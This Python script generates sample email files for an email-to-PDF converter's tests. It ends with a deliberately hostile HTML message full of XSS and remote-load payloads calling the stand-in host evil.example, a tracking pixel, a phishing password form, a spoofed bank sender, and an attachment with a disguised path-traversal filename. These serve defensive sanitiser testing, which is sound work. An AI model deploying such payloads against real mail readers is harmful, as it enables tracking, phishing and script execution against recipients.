# Made-up emails for the Email to PDF tests, written by Python's own mail library where the rules matter.
# Already run; the results are in tests/samples/mail. Run again with: python tests/make-mail-samples.py
import base64, os, pathlib
from email import encoders, policy
from email.message import EmailMessage
from email.mime.base import MIMEBase
from email.mime.image import MIMEImage
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
from email.header import Header
here = pathlib.Path(__file__).parent; out = here / 'samples' / 'mail'; out.mkdir(parents=True, exist_ok=True)
png = (here / 'fixtures' / 'photo.png').read_bytes(); pdf = (here / 'fixtures' / 'council-3.pdf').read_bytes(); locked = (here / 'fixtures' / 'locked.pdf').read_bytes()
save = lambda n, b: (out / n).write_bytes(b)

# Plain text, quoted-printable Latin-1, a long line and a link.
m = EmailMessage(policy=policy.SMTP); m['From'] = 'Zoë Müller <zoe@example.com>'; m['To'] = 'Ali Raza <ali@example.org>, team@example.org'; m['Cc'] = '"Shah, Sana" <sana@example.org>'
m['Date'] = 'Tue, 14 Jan 2025 21:05:33 +0500'; m['Subject'] = 'Café menu — déjà vu'; m['Message-ID'] = '<1@example.com>'
m.set_content('Hello Ali,\n\nThe crème brûlée costs £4.50. ' + 'This sentence is part of a long line. ' * 12 + '\n\nSee https://example.com/menu?a=1&b=2.\n\n> Quoted line one\n> Quoted line two\n', charset='iso-8859-1', cte='quoted-printable'); save('plain.eml', bytes(m))

# HTML with a picture kept inside it, and three attachments, one of them a locked PDF.
m = EmailMessage(policy=policy.SMTP); m['From'] = 'accounts@example.com'; m['To'] = 'buyer@example.org'; m['Date'] = 'Mon, 13 Jan 2025 08:00:00 -0800'; m['Subject'] = 'Your January invoice'
m.set_content('Plain version'); m.add_alternative('<html><head><style>p{font-family:Calibri,sans-serif;font-size:15px} .t td{border:1px solid #888;padding:6px}</style></head><body bgcolor="#eef6ff"><p>Dear customer, your invoice is <b>attached</b>.</p><img src="cid:logo@x" width="200" alt="Logo"><table class="t"><tr><td>Total</td><td>£120.00</td></tr></table><p><a href="https://example.com/pay">Pay online</a></p></body></html>', subtype='html')
m.get_payload()[1].add_related(png, 'image', 'png', cid='<logo@x>'); m.add_attachment(pdf, maintype='application', subtype='pdf', filename='invoice.pdf'); m.add_attachment(png, maintype='image', subtype='png', filename='receipt photo.png'); m.add_attachment(locked, maintype='application', subtype='pdf', filename='locked.pdf'); m.add_attachment(b'MZ not a real program', maintype='application', subtype='octet-stream', filename='..\\..\\setup\u202efdp.exe'); save('invoice.eml', bytes(m))

# Urdu in UTF-8 base64, and Arabic in windows-1256 with encoded names.
m = MIMEText('<div dir="rtl"><p>محترم علی، آپ کی درخواست منظور ہو گئی ہے۔</p><p>شکریہ</p></div>', 'html', 'utf-8'); m['From'] = Header('دفتر داخلہ', 'utf-8').encode() + ' <office@example.pk>'; m['To'] = 'ali@example.org'; m['Date'] = 'Wed, 15 Jan 2025 10:30:00 +0500'; m['Subject'] = Header('درخواست کی منظوری', 'utf-8'); save('urdu.eml', m.as_bytes())
m = MIMEText('مرحبا بكم في اجتماع يوم الأحد.', 'plain', 'windows-1256'); m['From'] = Header('سارة', 'windows-1256').encode() + ' <sara@example.com>'; m['To'] = 'ali@example.org'; m['Date'] = 'Sun, 12 Jan 2025 09:00:00 GMT'; m['Subject'] = Header('اجتماع', 'windows-1256'); save('arabic-1256.eml', m.as_bytes())
# Right to left with numbers, brackets and Latin words, which is where punctuation goes astray.
m = MIMEText('<body dir="rtl"><p>محترم علی، آپ کی درخواست (نمبر 12,345) منظور ہو گئی ہے۔</p><p>مرحباً بكم في (الاجتماع) يوم الأحد.</p></body>', 'html', 'utf-8'); m['From'] = 'a@example.com'; m['To'] = 'b@example.com'; m['Date'] = 'Thu, 16 Jan 2025 10:30:00 +0500'; m['Subject'] = 'Mixed'; save('mixed-rtl.eml', m.as_bytes())
# Japanese in ISO-2022-JP, and Russian in KOI8-R.
m = MIMEText('こんにちは。会議は三時です。', 'plain', 'iso-2022-jp'); m['From'] = 'a@example.jp'; m['To'] = 'b@example.jp'; m['Date'] = 'Thu, 16 Jan 2025 15:00:00 +0900'; m['Subject'] = Header('会議のお知らせ', 'iso-2022-jp'); save('japanese.eml', m.as_bytes())
m = MIMEText('Привет! Встреча в пять.', 'plain', 'koi8-r'); m['From'] = 'a@example.ru'; m['To'] = 'b@example.ru'; m['Date'] = 'Fri, 17 Jan 2025 17:00:00 +0300'; m['Subject'] = Header('Встреча', 'koi8-r'); save('russian.eml', m.as_bytes())

# A forwarded message inside another, without a date or a subject outside.
inner = EmailMessage(policy=policy.SMTP); inner['From'] = 'first@example.com'; inner['To'] = 'second@example.com'; inner['Subject'] = 'The original'; inner['Date'] = 'Wed, 01 Jan 2025 12:00:00 +0000'; inner.set_content('Words from the first person.\n')
m = MIMEMultipart('mixed'); m['From'] = 'second@example.com'; m['To'] = 'third@example.com'; m.attach(MIMEText('Please read what is below.\n', 'plain')); p = MIMEBase('message', 'rfc822'); p.set_payload([inner]); m.attach(p); save('forwarded.eml', m.as_bytes())

# Encrypted: nothing to read.
m = MIMEBase('application', 'pkcs7-mime', name='smime.p7m', **{'smime-type': 'enveloped-data'}); m['From'] = 'a@example.com'; m['To'] = 'b@example.com'; m['Subject'] = 'Secret'; m['Date'] = 'Fri, 17 Jan 2025 17:00:00 +0000'; m.set_payload(b'\x30\x80' + bytes(200)); encoders.encode_base64(m); m.add_header('Content-Disposition', 'attachment', filename='smime.p7m'); save('encrypted.eml', m.as_bytes())

# Long: many pages.
m = EmailMessage(policy=policy.SMTP); m['From'] = 'log@example.com'; m['To'] = 'ops@example.com'; m['Date'] = 'Sat, 18 Jan 2025 00:00:00 +0000'; m['Subject'] = 'Long report'; m.set_content('\n'.join(f'Line {i} of the report says all is well.' for i in range(1, 2001))); save('long.eml', bytes(m))

# Hostile: every way we know to run something, call home, or cover the real sender. 192.0.2.x and evil.example lead nowhere.
E = 'https://evil.example'
bad = f'''<html><head><base href="{E}/"><meta http-equiv="refresh" content="0;url={E}/refresh"><link rel="stylesheet" href="{E}/a.css"><link rel="preload" as="image" href="{E}/preload.png"><title>x</title>
<style>@import url("{E}/import.css"); @import '{E}/import2.css'; @font-face{{font-family:Spy;src:url({E}/font.woff)}} body{{background:url({E}/bg.png)}} .c{{background-image:u\\72l({E}/escaped.png)}} .d{{background:image-set("{E}/set.png" 1x)}} .e{{content:url({E}/content.png);list-style-image:url( '{E}/list.png' )}} .f{{cursor:url({E}/cur.png),auto}} span{{color:#fff}} div{{display:none}} #shown,#shown div{{display:block}}</style></head>
<body onload="fetch('{E}/onload')" background="{E}/bodybg.png"><div id="shown"><p>Dear friend, this text is safe to read.</p>
<script>fetch('{E}/script');window.top.HACKED=1;parent.HACKED=1</script><img src="{E}/open.gif?id=ali" width="1" height="1"><img src="{E}/big.png" width="300" height="100" alt="Sale banner"><img src=x onerror="parent.HACKED=2;fetch('{E}/onerror')"><img srcset="{E}/srcset.png 1x" src="//evil.example/protocol.png">
<picture><source srcset="{E}/source.png"><img src="{E}/picture.png"></picture><video poster="{E}/poster.png" src="{E}/v.mp4" autoplay></video><audio src="{E}/a.mp3" autoplay></audio><iframe src="{E}/frame"></iframe><iframe srcdoc="<script>parent.HACKED=3</script><img src='{E}/srcdoc.png'>"></iframe><object data="{E}/o.swf"></object><embed src="{E}/e.swf">
<form action="{E}/form"><input name="password" type="password" autofocus onfocus="parent.HACKED=4"><button formaction="{E}/f2">Sign in</button></form>
<svg width="50" height="50"><image href="{E}/svg.png" width="50" height="50"/><image xlink:href="{E}/svg2.png" width="5" height="5"/><script>parent.HACKED=5</script><use href="{E}/u.svg#a"/><foreignObject><img src="{E}/fo.png"></foreignObject><style>@import '{E}/svg.css';</style></svg>
<table background="{E}/table.png"><tr><td background="{E}/td.png" style="background:url('{E}/inline.png')">Cell text</td></tr></table><p class="c d e f" style="background:u\\72l({E}/inline-escaped.png);list-style:url({E}/ls.png)">Styled text</p>
<a href="javascript:parent.HACKED=6">Bad link</a> <a href="{E}/ok" ping="{E}/ping">Web link</a> <a href="data:text/html,<script>1</script>">Data link</a>
<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src={E}/mxss.png onerror=parent.HACKED=7&gt;"></table></math>
<div style="position:fixed;top:0;left:0;width:900px;height:120px;background:#ffffff;z-index:9">From: Your Bank</div><div style="margin-top:-900px">Moved up over the sender</div></div></body></html>'''
m = MIMEText(bad, 'html', 'utf-8'); m['From'] = '"security@yourbank.example" <crook@evil.example>'; m['To'] = 'victim@example.org'; m['Date'] = 'Sat, 18 Jan 2025 03:00:00 +0200'; m['Subject'] = 'Urgent <script>parent.HACKED=8</script><img src=x onerror=parent.HACKED=9>'; save('hostile.eml', m.as_bytes())
(out / 'not-an-email.eml').write_text('Just some words in a file.\nNothing else.\n'); save('really-msg.eml', bytes.fromhex('d0cf11e0a1b11ae1') + bytes(600))
print(*sorted(p.name for p in out.iterdir()))
